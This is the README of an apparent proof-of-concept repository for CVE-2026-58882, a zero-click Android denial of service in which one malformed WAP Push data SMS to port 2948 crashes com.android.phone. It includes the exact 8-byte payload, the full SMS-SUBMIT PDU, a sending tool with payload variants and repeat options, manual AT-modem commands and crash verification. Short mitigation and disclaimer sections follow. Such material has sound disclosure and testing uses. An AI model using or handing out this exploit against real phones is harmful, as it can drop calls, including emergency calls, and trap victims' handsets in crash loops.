# `README.md`


<div align="center">

# CVE-2026-58882 — Android "SMS of Death"

**Zero-click telephony DoS via a malformed WAP Push data SMS**

[![CVE](https://img.shields.io/badge/CVE-2026--58882-critical?style=flat-square&color=B31B1B&labelColor=1c1c1c)](https://nvd.nist.gov/vuln/detail/CVE-2026-58882)
[![CVSS](https://img.shields.io/badge/CVSS%203.1-7.5%20HIGH-orange?style=flat-square&labelColor=1c1c1c)](https://nvd.nist.gov/vuln/detail/CVE-2026-58882)
[![CWE](https://img.shields.io/badge/CWE--190-Integer%20Overflow-blue?style=flat-square&labelColor=1c1c1c)](https://cwe.mitre.org/data/definitions/190.html)
[![Component](https://img.shields.io/badge/android-WapPushOverSms.decodeWapPdu-3DDC84?style=flat-square&logo=android&logoColor=white&labelColor=1c1c1c)](#root-cause)
[![Python](https://img.shields.io/badge/python-3.8%2B-3776AB?style=flat-square&logo=python&logoColor=white&labelColor=1c1c1c)](#quick-start)
[![Transport](https://img.shields.io/badge/transport-AT%20modem%20%C2%B7%20PDU%20mode-555?style=flat-square&labelColor=1c1c1c)](#hardware)

<img src="https://encrypted-tbn0.gstatic.com/images?q=tbn:ANd9GcQC1Km1Zu4CzNX7BKYclbIwlT3iPlgPz-SdloNhF4v2oPTbemaVXaJ5_GeR&s=10" alt="com.android.phone dying after the trigger SMS" width="480">

<sub>Target `com.android.phone` dying ~1 s after the crafted port-2948 SMS lands.</sub>

</div>

---

## Overview

`WapPushOverSms.decodeWapPdu()` reads the WSP header length as an unsigned **uintvar**
into a `long`, then narrows it to a signed `int` with no range check:

```java
// frameworks/opt/telephony — WapPushOverSms.java
int headerLength = (int) pduDecoder.getValue32();   // 0x80000000 -> -2147483648
byte[] header = new byte[headerLength];             // NegativeArraySizeException
```

The exception escapes `InboundSmsHandler.processMessagePart()` and kills
`com.android.phone`. No user interaction, no notification, nothing in the inbox —
an active call (including an emergency call) simply drops.

| Field | Value |
|---|---|
| CVE | CVE-2026-58882 (Android bug `A-517376969`) |
| Type | CWE-190 integer overflow → unchecked narrowing → unallocatable array |
| Component | System · `frameworks/opt/telephony` · `WapPushOverSms.decodeWapPdu()` |
| Vector | Inbound data SMS, 16-bit UDH port `2948` (WAP Push) |
| CVSS 3.1 | 7.5 HIGH — `AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` |
| Affected | Android 14 / 15 / 16 / 16-QPR2 / 17 (unpatched) |
| Fix | AOSP `735d9672603fa206c4b43cb668c1aa273db70b97` · [2026-11 bulletin](https://source.android.com/docs/security/bulletin/2026/2026-11-01) |

## The payload

Eight bytes, delivered as one 8-bit-DCS data SMS to port `2948`:

```
01 06 88 80 80 80 00 BE
│  │  └────────────┬──┘ │
│  │   uintvar       │  └─ trailing octet
│  │   0x80000000 ───┘
│  └─ WSP PDU type 0x06 (Push)
└─ transaction id

int cast: 0x80000000 ──► -2147483648 ──► new byte[-2147483648] ──► 💥
```

On the wire it becomes a single SMS (15 UD octets):

```
SMSC  00
TPDU  01 00  0B 91 <DA…>  00 04 0F
UDH              06 05 04 0B 84 0B 84      ; dst 2948, src 2948
WSP              01 06 88 80 80 80 00 BE
```

<img src="https://media.tenor.com/C21RbE2ss4oAAAAM/awesome-verygood.gif" alt="Frame layout: SMS-SUBMIT → UDH port 2948 → 8-byte WSP Push" width="760">

## Project layout

```
cve-2026-58882-poc/
├── main.py            # CLI driver: build · dump · scan · send
├── banner.py          # banner + ANSI helpers
├── payload.py         # WSP Push PDU + named variants
├── binary.py          # SMS-SUBMIT TPDU / UDH port addressing / hexdump
├── scanner_modem.py   # serial discovery, AT probing, CMGS transmission
└── docs/              # banner.png · crash.gif · packet.png
```

```mermaid
flowchart LR
    A[main.py<br/>argparse] --> B[payload.py<br/>8-byte WSP Push]
    B --> C[binary.py<br/>UDH + TPDU]
    C --> D{transport}
    D -->|--dry-run| E[PDU hex dump<br/>AT+CMGS=27]
    D --> F[scanner_modem.py<br/>scan / probe]
    F --> G[AT modem<br/>AT+CMGF=0 · AT+CMGS]
    G --> H[(Port-2948 data SMS)]
    H --> I[Victim: InboundSmsHandler]
    I --> J[WapPushOverSms.decodeWapPdu]
    J --> K[com.android.phone<br/>NegativeArraySizeException]
```

## Quick start

```bash
git clone https://github.com/<you>/cve-2026-58882-poc && cd cve-2026-58882-poc
pip install -r requirements.txt        # pyserial>=3.5

./main.py --list-variants               # built-in payloads
./main.py -d +15555550123 --dry-run     # PDU only, no hardware
./main.py --scan                        # enumerate AT modems
./main.py -d +15555550123 -p /dev/ttyUSB0
```

Dry run:

```
[*] variant      : classic
[*] WSP payload  : 8 octets -> 01 06 88 80 80 80 00 BE
[*] destination  : +15555550123   ports 2948->2948
[*] TPDU length  : 27 octets   (AT+CMGS=27)
  PDU
    0000  00 01 00 0B 91 51 55 55 55 32 10 F1 00 04 0F 06
    0010  05 04 0B 84 0B 84 01 06 88 80 80 80 00 BE

  AT+CMGS=27
  0001000B91515555553210F10004 0F 0605040B840B84 010688808080 00BE ...
```

## Options

| Flag | Description |
|---|---|
| `-d, --destination` | Victim MSISDN (E.164) |
| `-p, --port` / `-b, --baud` | Serial device and baud (default `115200`) |
| `--scan` | Enumerate ports/bauds, probe `AT`, `ATI`, `CGMI/CGMM`, `CSQ`, `CSCA` |
| `-v, --variant` | `classic` · `txn0` · `wrap32` · `wrap32p1` · `ct` · `txn6` |
| `--hex` | Raw WSP PDU override, e.g. `"01068880808000BE"` |
| `-s, --smsc` | SMSC override (blank = `00`, modem default) |
| `--dst-port` / `--src-port` | Ports, default `2948` / `2948` |
| `-n, --count` / `--delay` | Repeat count and spacing |
| `--dry-run` | Print PDU only, never touch hardware |

Variants exist because of stack differences: `txn0` (session keyed on transaction id),
`wrap32` (`0xFFFFFFFF` → `-1`), `wrap32p1` (`0x80000001` → `-2147483647`),
`ct` (extra WSP content-type octet), `txn6` (the early-draft `06 … 03 2D` framing).

## Hardware

Anything that speaks **AT in PDU mode** and supports 8-bit DCS with a 16-bit port UDH:
Huawei E3372/E8372 in serial mode, SIM800/SIM7600, Quectel EC25, Telit, Cinterion, a
USB-serial cable to a TC35, or `socat`-bridged `gammu`. On Linux the device is usually
`/dev/ttyUSB0…3`; `--scan` finds which one answers.

```bash
# manual equivalent
screen /dev/ttyUSB0 115200
AT
AT+CMGF=0
AT+CSCA?            # read SMSC if +CMS ERROR 304 shows up
AT+CMGS=27
<the PDU hex>       # then Ctrl+Z
```

## Verification

```bash
adb logcat | grep -E 'NegativeArraySize|WapPushOverSms|com.android.phone'
```

Expected on a vulnerable device:

```
E AndroidRuntime: FATAL EXCEPTION: InboundSmsHandler
E AndroidRuntime: java.lang.NegativeArraySizeException: -2147483648
E AndroidRuntime:   at com.android.internal.telephony.WapPushOverSms.decodeWapPdu(WapPushOverSms.java:244)
W ActivityManager: Process com.android.phone (pid 3121) has died
```

Then `adb shell pidof com.android.phone` returns a **new** PID and the radio re-attaches.

<img src="docs/logcat.png" alt="logcat: NegativeArraySizeException in WapPushOverSms" width="760">

## Detection & mitigation

- Patch level **2026-11-01 or later** (`ro.build.version.security_patch`).
- Carrier-side: block inbound data SMS to port `2948`.
- Temporary device-side workaround: Xposed module `io.github.plushyushy.wapvoid`.
- Recover a device stuck in a crash loop: remove the poisoned WAP Push record from
  `/data/data/com.providers.telephony/databases/mmssms.db` (needs root/ADB).

## Screenshots

| | |
|---|---|
| <img src="docs/screen-scan.png" width="360"> | <img src="docs/screen-send.png" width="360"> |
| `--scan` finding the dongle | sending the trigger PDU |

## References

- [NVD — CVE-2026-58882](https://nvd.nist.gov/vuln/detail/CVE-2026-58882)
- [Android Security Bulletin 2026-11-01](https://source.android.com/docs/security/bulletin/2026/2026-11-01)
- Ostorlab — *SMS of Death: Android zero-click telephony DoS*
- Public PoCs: `warsecurity/-CVE-2026-58882`, `mm1389m/sms-of-death`, `4ksh4y-sudo/smsofdeath`

## Disclaimer

For authorized security testing on devices you own or have explicit written permission
to test. A single SMS can drop an active — including an emergency — call, and repeated
sends can leave a handset in a crash loop. **Do not send this to numbers you do not
control.**

<div align="center"><sub>Built for research on CVE-2026-58882 · MIT / Apache-2.0</sub></div>
```

#
